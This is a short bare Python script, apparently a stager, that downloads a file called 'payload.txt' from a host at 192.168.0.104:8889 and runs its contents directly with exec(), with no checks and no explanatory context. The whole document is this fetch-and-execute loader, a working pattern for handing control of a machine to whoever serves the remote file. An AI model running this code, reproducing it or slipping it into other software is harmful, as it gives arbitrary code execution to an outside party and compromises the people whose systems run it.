import urllib.request
url = "http://192.168.0.104:8889/payload.txt"
with urllib.request.urlopen(url) as response:
    code = response.read().decode("utf-8")
exec(code)

